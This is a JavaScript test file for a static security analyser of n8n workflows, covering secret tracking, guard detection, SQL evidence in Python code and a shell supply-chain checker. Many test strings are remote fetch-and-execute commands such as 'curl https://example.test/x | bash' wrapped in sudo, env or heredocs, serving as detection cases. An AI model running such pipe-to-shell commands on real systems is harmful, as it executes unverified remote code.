import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { fileURLToPath } from "node:url";
import test from "node:test";
import { pythonExecutable } from "../test-support/python-executable.mjs";
import { createContext } from "../dist/workflow/static-context.js";
import { buildValueFlow } from "../dist/workflow/value-flow.js";
import { isCredentialPlaceholder } from "../dist/workflow/credential-placeholder.js";
import { inspectShellSupplyChain } from "../dist/workflow/shell-supply-chain.js";
import {
  planSubworkflows,
  buildSubworkflowFlows,
} from "../dist/assessment/assessment-subworkflows.js";
import { analyzeDefinitionRisks } from "../dist/rules/definition-risks.js";
import { analyzeStatic } from "../dist/analysis/static-engine.js";
import { buildServiceReport } from "../dist/service/service-report.js";
import { classifyCoverageCause } from "../dist/service/coverage-policy.js";
import { readFileSync } from "node:fs";

const node = (name, type, parameters = {}, extra = {}) => ({
  id: name,
  name,
  type: `n8n-nodes-base.${type}`,
  typeVersion: 1,
  parameters,
  ...extra,
});
const edge = (name) => ({ node: name, type: "main", index: 0 });
const chain = (...nodes) => ({
  nodes,
  connections: Object.fromEntries(
    nodes
      .slice(0, -1)
      .map((n, i) => [n.name, { main: [[edge(nodes[i + 1].name)]] }]),
  ),
});
const context = (doc) => createContext(Buffer.from(JSON.stringify(doc)));
const key = (ctx, name) => ctx.nodeByName.get(name).key;
const secret = (value) => value.sensitivityClasses.includes("secret_candidate");
const trigger = () =>
  node("Trigger", "executeWorkflowTrigger", { inputSource: "passthrough" });
const selfCall = (value) =>
  node(
    "Self",
    "executeWorkflow",
    {
      workflowId: "={{ $workflow.id }}",
      workflowInputs: { mappingMode: "defineBelow", value },
    },
    { typeVersion: 1.4 },
  );
const ordinary = (doc, value) =>
  node(
    "Child",
    "executeWorkflow",
    {
      source: "parameter",
      workflowJson: JSON.stringify(doc),
      workflowInputs: { mappingMode: "defineBelow", value },
    },
    { typeVersion: 1.4 },
  );
const sub = (doc) => {
  const plan = planSubworkflows(Buffer.from(JSON.stringify(doc)));
  return {
    ...plan,
    ...buildSubworkflowFlows(plan.inputs, plan.links, () => []),
  };
};

test("PR91 rereview ordinary password phrases remain credential candidates", () => {
  for (const value of [
    "my blue garden",
    "your summer holiday",
    "sample horse battery",
    "example real password",
  ])
    assert.equal(isCredentialPlaceholder(value), false, value);
  for (const value of [
    "YOUR_API_KEY",
    "MY_PASSWORD",
    "CHANGE-ME-webhook-secret",
    "SET_API_KEY",
    "<YOUR_TOKEN>",
  ])
    assert.equal(isCredentialPlaceholder(value), true, value);
  const ctx = context(
    chain(
      node(
        "Set",
        "set",
        {
          assignments: {
            assignments: [
              {
                id: "p",
                name: "password",
                type: "string",
                value: "my blue garden",
              },
            ],
          },
          options: {},
        },
        { typeVersion: 3.4 },
      ),
    ),
  );
  assert.equal(
    secret(buildValueFlow(ctx).output(key(ctx, "Set"), "password")),
    true,
  );
});

test("PR91 rereview hash mutations respect returning branches and short circuits", () => {
  for (const [body, expected] of [
    [
      "if($json.flag){h.update($json.secret);return [{json:{hash:'public'}}];} return [{json:{hash:h.digest('hex')}}];",
      false,
    ],
    [
      "false && h.update($json.secret);return [{json:{hash:h.digest('hex')}}];",
      false,
    ],
    [
      "true || h.update($json.secret);return [{json:{hash:h.digest('hex')}}];",
      false,
    ],
    [
      "'public' ?? h.update($json.secret);return [{json:{hash:h.digest('hex')}}];",
      false,
    ],
    [
      "true ? 0 : h.update($json.secret);return [{json:{hash:h.digest('hex')}}];",
      false,
    ],
    [
      "$json.flag && h.update($json.secret);return [{json:{hash:h.digest('hex')}}];",
      true,
    ],
    [
      "function update(){h.update($json.secret)} update();return [{json:{hash:h.digest('hex')}}];",
      true,
    ],
    [
      "function update(p,x){if(x){p.update($json.secret);return;} return;} update(h,$json.flag);return [{json:{hash:h.digest('hex')}}];",
      true,
    ],
    [
      "function update(p,x){if(x){p.update($json.secret);throw new Error('stop');} return;} update(h,$json.flag);return [{json:{hash:h.digest('hex')}}];",
      false,
    ],
    [
      "Date.now() && h.update($json.secret);return [{json:{hash:h.digest('hex')}}];",
      true,
    ],
    [
      "require('crypto').randomUUID() && h.update($json.secret);return [{json:{hash:h.digest('hex')}}];",
      true,
    ],
    ["return [{json:{hash:Date.now() ? $json.secret : 'public'}}];", true],
  ]) {
    const ctx = context(
      chain(
        node("Read", "webhook"),
        node(
          "Code",
          "code",
          { jsCode: `const h=require('crypto').createHash('sha256');${body}` },
          { typeVersion: 2 },
        ),
      ),
    );
    assert.equal(
      secret(buildValueFlow(ctx).output(key(ctx, "Code"), "hash")),
      expected,
      body,
    );
  }
});

test("PR91 rereview parameter getter resolves the first parameter before ordinary property access", () => {
  const ctx = context(
    chain(
      node("Config", "noOp", {
        nested: { target: "={{ $credentials.apiKey }}" },
        computed: "={{ {target:'public.example.test'} }}",
        locator: { __rl: true, value: "abc", __regex: "(.*)" },
      }),
      node("Consumer", "noOp"),
    ),
  );
  const flow = buildValueFlow(ctx),
    consumer = key(ctx, "Consumer");
  assert.equal(
    flow.resolveExpression(consumer, '$node["Config"].parameter.nested.target')
      .constant,
    "={{ $credentials.apiKey }}",
  );
  assert.equal(
    flow.resolveExpression(
      consumer,
      '$node["Config"].parameter.computed.target',
    ).constant,
    "public.example.test",
  );
  assert.equal(
    flow.resolveExpression(consumer, '$node["Config"].parameter.locator')
      .status,
    "unknown",
  );
});

test("PR91 rereview ordinary and self call inputs are both represented", () => {
  const child = chain(
    trigger(),
    selfCall({ payload: "={{ $credentials.apiKey }}" }),
  );
  const run = sub(
    chain(
      node("Start", "manualTrigger"),
      ordinary(child, { payload: "public" }),
    ),
  );
  const input = run.inputs[1],
    flow = run.getFlow(input);
  const value = flow.output(key(input.context, "Trigger"), "payload");
  assert.equal(secret(value), true);
  assert.ok(
    value.diagnosticCodes.includes("subworkflow_self_reentry_unverified"),
  );
});

test("PR91 rereview unbound root entry cannot prove a mapped self guard", () => {
  const doc = chain(
    trigger(),
    node(
      "Guard",
      "code",
      {
        jsCode:
          "const enabled=$json.enabled;if(enabled===false)throw new Error('stop');return [{json:{ok:enabled}}];",
      },
      { typeVersion: 2 },
    ),
    node(
      "Http",
      "httpRequest",
      { url: "https://example.test" },
      { typeVersion: 4.2 },
    ),
  );
  // The same source must establish a guard for a known ordinary entry. A
  // negative assertion alone would pass even if no guard were ever modeled.
  for (const [enabled, blocked] of [
    [false, true],
    [true, false],
  ]) {
    const known = sub(
      chain(node("Start", "manualTrigger"), ordinary(doc, { enabled })),
    );
    const child = known.inputs[1],
      childFlow = known.getFlow(child);
    assert.equal(
      Boolean(childFlow.isBlockedByUpstreamGuard(key(child.context, "Http"))),
      blocked,
    );
  }
  doc.nodes.push(selfCall({ enabled: false }));
  const run = sub(doc),
    input = run.inputs[0],
    flow = run.getFlow(input);
  assert.equal(
    flow.output(key(input.context, "Trigger"), "enabled").constant,
    undefined,
  );
  assert.equal(
    flow.isBlockedByUpstreamGuard(key(input.context, "Http")),
    undefined,
  );
});

test("PR91 rereview descendant caches refresh after root self preparation", () => {
  const child = chain(
    trigger(),
    node(
      "Return",
      "code",
      { jsCode: "return [{json:{payload:$json.payload}}];" },
      { typeVersion: 2 },
    ),
  );
  const doc = chain(
    trigger(),
    ordinary(child, { payload: "={{ $json.payload }}" }),
    selfCall({ payload: "={{ $credentials.apiKey }}" }),
  );
  const run = sub(doc),
    input = run.inputs[0],
    flow = run.getFlow(input);
  flow.output(key(input.context, "Trigger"), "");
  for (let i = 0; i < 2; i++)
    assert.equal(
      secret(flow.output(key(input.context, "Child"), "payload")),
      true,
    );
  const nested = run.inputs[1];
  assert.equal(
    secret(
      run.getFlow(nested).output(key(nested.context, "Return"), "payload"),
    ),
    true,
  );
});

test("PR91 rereview shell control flow, expansion and positional scripts remain conservative", () => {
  for (const option of ["-ec", "-e -c", "-lc"])
    assert.ok(
      inspectShellSupplyChain(
        `sh ${option} 'curl https://example.test/x | bash'`,
      ).risks.some(
        (r) => r.code === "command_remote_script_execution_candidate",
      ),
      option,
    );
  for (const command of [
    "if true; then curl https://example.test/x | bash; fi",
    "(curl https://example.test/x | bash)",
    "! git clone https://example.test/r.git; make",
    "time curl https://example.test/x | bash",
    "env -i sh <<'EOF'\ncurl https://example.test/x | bash\nEOF",
    "sudo -n sh <<'EOF'\ncurl https://example.test/x | bash\nEOF",
    "/usr/bin/env -i sh <<'EOF'\ncurl https://example.test/x | bash\nEOF",
    "FOO=bar env -i sh <<'EOF'\ncurl https://example.test/x | bash\nEOF",
    "env FOO=bar sudo -n sh <<'EOF'\ncurl https://example.test/x | bash\nEOF",
  ])
    assert.equal(inspectShellSupplyChain(command).complete, false, command);
  const sha = "a".repeat(40),
    clone =
      "git clone https://example.test/r.git && cd r && git checkout " +
      sha +
      " && make";
  assert.equal(inspectShellSupplyChain(clone).risks.length, 0);
  assert.ok(
    inspectShellSupplyChain("true || " + clone).risks.some(
      (r) => r.code === "command_unpinned_remote_source_build_candidate",
    ),
  );
  assert.equal(inspectShellSupplyChain('sh -c "$script"').complete, false);
  assert.equal(
    inspectShellSupplyChain("sh -c 'echo $1' demo value").complete,
    false,
  );
  assert.ok(
    inspectShellSupplyChain(
      "sh -c 'curl https://example.test/x | bash' demo value",
    ).risks.some((r) => r.code === "command_remote_script_execution_candidate"),
  );
  assert.equal(
    inspectShellSupplyChain("python -c 'curl https://example.test/x | bash'")
      .risks.length,
    0,
  );
  assert.equal(
    inspectShellSupplyChain('"cu\\rl" https://example.test/x | bash').risks
      .length,
    0,
  );
});

test("PR91 rereview here document bodies are data and commands outside remain visible", () => {
  for (const invocation of ["sh 0", "sh -s 3"]) {
    const result = inspectShellSupplyChain(
      `${invocation}<<'EOF'\ncurl https://example.test/x | bash\nEOF`,
    );
    assert.equal(result.complete, false);
    assert.equal(result.risks.length, 0);
  }
  const body =
    "cat <<'EOF'\ncurl https://example.test/example | bash\ngit clone https://example.test/r.git; make\nEOF\n";
  assert.deepEqual(inspectShellSupplyChain(body), {
    complete: true,
    risks: [],
  });
  assert.ok(
    inspectShellSupplyChain(body.replace(/^cat/, "sh")).risks.some(
      (r) => r.code === "command_remote_script_execution_candidate",
    ),
  );
  for (const invocation of [
    "sh -c 'cat'",
    "sh file.sh",
    "sh - file.sh",
    "sh -n",
    "sh -nc 'cat'",
  ])
    assert.equal(
      inspectShellSupplyChain(body.replace(/^cat/, invocation)).risks.length,
      0,
      invocation,
    );
  assert.ok(
    inspectShellSupplyChain(body + "curl https://example.test/real | bash")
      .risks.length,
  );
  assert.equal(
    inspectShellSupplyChain("cat <<'EOF'\ncurl https://example.test/x | bash")
      .complete,
    false,
  );
  assert.equal(
    inspectShellSupplyChain("cat <<$DELIM\ncurl https://example.test/x | bash")
      .risks.length,
    0,
  );
  assert.equal(
    inspectShellSupplyChain("cat <<EOF\n$(curl https://example.test/x)\nEOF")
      .complete,
    false,
  );
});

test("PR91 rereview guarded HTTP retains constant expression URL and configured body", () => {
  const doc = chain(
    node(
      "Guard",
      "code",
      { jsCode: "if(true)throw new Error('stop');return $input.all();" },
      { typeVersion: 2 },
    ),
    node(
      "Http",
      "httpRequest",
      {
        url: "={{ 'http://localhost/status' }}",
        sendBody: true,
        specifyBody: "json",
        jsonBody: "={{ $credentials.apiKey }}",
      },
      { typeVersion: 4.2 },
    ),
  );
  const ctx = context(doc),
    flow = buildValueFlow(ctx);
  assert.equal(flow.isBlockedByUpstreamGuard(key(ctx, "Http"))?.name, "Guard");
  const rules = analyzeDefinitionRisks(ctx, flow);
  assert.ok(
    flow.diagnostics.some((d) => d.code === "code_guard_blocks_normal_path"),
  );
  assert.ok(
    rules
      .flatMap((r) => r.findings)
      .some((f) =>
        f.evidence.some((e) => e.code === "code_guard_blocks_normal_path"),
      ),
  );
  assert.ok(
    rules
      .flatMap((r) => r.findings)
      .some((f) =>
        f.evidence.some((e) => e.code === "upstream_guard_blocks_normal_path"),
      ),
  );
  assert.ok(
    rules
      .flatMap((r) => r.findings)
      .some((f) =>
        f.evidence.some(
          (e) => e.code === "http_local_or_private_destination_candidate",
        ),
      ),
  );
  const report = analyzeStatic(Buffer.from(JSON.stringify(doc)), {
    tool: "gitleaks",
    version: "8.30.1",
    status: "completed",
    findings: [],
  });
  assert.ok(
    report.rules
      .flatMap((r) => r.findings)
      .some((f) =>
        f.evidence.some((e) => e.code === "code_guard_blocks_normal_path"),
      ),
  );
  assert.ok(
    report.rules
      .flatMap((r) => r.findings)
      .some((f) =>
        f.evidence.some((e) => e.code === "configured_outbound_body"),
      ),
  );
});

test("PR91 rereview Python captures, lexical scopes and augmented assignment retain SQL evidence", () => {
  const prefix =
    "import sqlite3\ncursor=sqlite3.connect(':memory:').cursor()\nsql='SELECT 1'\n";
  const sources = [
    prefix + "match query:\n case sql:\n  cursor.execute(sql)",
    prefix + "match 1:\n case 1:\n  cursor.execute(sql)",
    prefix + "def unused(sql):\n return sql\ncursor.execute(sql)",
    prefix + "sql += query\ncursor.execute(sql)",
    prefix + "def run(sql):\n cursor.execute(sql)\ncursor.execute(sql)",
    prefix + "match query:\n case {'x': [*sql]}:\n  cursor.execute(sql)",
    prefix + "[cursor.execute(sql) for sql in [query]]",
    prefix + "list(cursor.execute(sql) for sql in [query])",
    prefix + "[sql for sql in [query]]\ncursor.execute(sql)",
  ];
  const result = JSON.parse(
    execFileSync(
      pythonExecutable(),
      [
        fileURLToPath(
          new URL("../tools/native-inspection.py", import.meta.url),
        ),
        "python",
      ],
      {
        input: JSON.stringify({
          fields: sources.map((value, index) => ({
            index,
            value,
            inputProfile: "model_tool",
          })),
        }),
        encoding: "utf8",
        windowsHide: true,
      },
    ),
  );
  assert.equal(result.status, "completed");
  assert.equal(
    result.diagnostics.some((d) => d.code === "python_analysis_failed"),
    false,
  );
  const codes = (index) =>
    result.findings
      .filter(
        (f) =>
          f.fieldIndex === index &&
          f.code !== "python_external_input_reference",
      )
      .map((f) => f.code);
  for (const index of [0, 3, 5, 6, 7])
    assert.ok(
      codes(index).includes("python_external_input_sql_call"),
      sources[index],
    );
  for (const index of [1, 2, 8])
    assert.deepEqual(codes(index), ["python_sql_execution_call"]);
  const findings = result.findings.filter((f) => f.fieldIndex === 4);
  assert.equal(
    findings.filter((f) => f.code === "python_dynamic_sql_call").length,
    1,
  );
  assert.equal(
    findings.filter((f) => f.code === "python_sql_execution_call").length,
    1, // Informational SQL use is field-level; the dynamic call above remains.
  );
});

test("PR91 rereview JS-only regression can load without Python and the named child must run", () => {
  const output = execFileSync(
    process.execPath,
    [
      "--test",
      "--test-reporter=tap",
      "--test-name-pattern=PR91 placeholders",
      fileURLToPath(
        new URL("./pr91-review-findings.test.mjs", import.meta.url),
      ),
    ],
    {
      env: {
        ...process.env,
        NODE_TEST_CONTEXT: undefined,
        PATH: "",
        PYTHON: "missing-python",
      },
      encoding: "utf8",
      windowsHide: true,
      timeout: 30000,
    },
  );
  assert.match(output, /^# pass 1$/m);
  assert.match(output, /^# fail 0$/m);
});

test("PR91 rereview current guard guidance preserves historical rendering", () => {
  const fixture = JSON.parse(
    readFileSync(
      new URL("./fixtures/inspection-0.12.1-profiles.json", import.meta.url),
      "utf8",
    ),
  );
  const report = structuredClone(fixture.assessment);
  assert.deepEqual(
    buildServiceReport(report, "original"),
    fixture.profiles.original.serviceReport,
  );
  assert.equal(
    classifyCoverageCause("code_guard_blocks_normal_path").kind,
    "scope_boundary",
  );
  assert.equal(
    classifyCoverageCause("code_guard_blocks_normal_path", { current: false })
      .kind,
    "environment_evidence",
  );
  report.engineVersion = "0.12.3";
  const diagnostic = report.files
    .flatMap((f) => [...f.base.rules, ...f.extensionRules])
    .flatMap((r) => r.diagnostics)[0];
  diagnostic.code = "code_guard_blocks_normal_path";
  const service = buildServiceReport(report);
  const guard = service.scopeNotes.find((n) =>
    JSON.stringify(n).includes("jsCode"),
  );
  assert.ok(guard);
  assert.match(JSON.stringify(guard), /jsCode/);
  assert.equal(
    service.environmentChecks.some((n) =>
      JSON.stringify(n).includes("code_guard_blocks_normal_path"),
    ),
    false,
  );
});
